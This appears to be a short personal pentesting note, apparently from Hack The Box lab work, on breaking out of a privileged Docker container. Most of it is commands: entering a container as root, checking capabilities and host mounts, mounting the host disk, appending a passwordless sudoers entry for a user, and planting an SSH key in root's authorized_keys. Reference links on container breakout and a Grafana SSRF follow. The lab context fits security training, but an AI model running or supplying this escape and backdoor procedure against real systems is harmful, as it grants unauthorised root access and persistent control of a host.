```
exec -i -u root

sudo /snap/bin/docker exec -i -u root e6ff5b1cbc85

### Find container ID
ps aux | grep containerd-shim
ps aux | grep -E "docker|container"

Check for privilege escalation vectors inside the container:

cat /proc/self/status | grep Cap
mount | grep host
ls -la /mnt /media /host 2>/dev/null

If the container is privileged or has CAP_SYS_ADMIN, escape to host:

# Find host filesystem mount
mkdir -p /mnt/host
mount /dev/sda1 /mnt/host  # or similar device

# Modify host files
echo 'boris ALL=(ALL) NOPASSWD: ALL' >> /mnt/host/etc/sudoers
# or add SSH key
cp /root/.ssh/id_rsa.pub /mnt/host/root/.ssh/authorized_keys
```

Escape by using CAP
 
* https://hacktricks.wiki/en/linux-hardening/interesting-files-permissions/linux-capabilities.html
* https://blog.1nf1n1ty.team/hacktricks/linux-hardening/privilege-escalation/docker-security/docker-breakout-privilege-escalation#mounting-disk-poc1
* https://securelayer7.net/learn/containers/what-is-a-privileged-container

### Not docker,
But HTB data Grafana - https://hackviser.com/tactics/pentesting/services/grafana#ssrf-via-datasources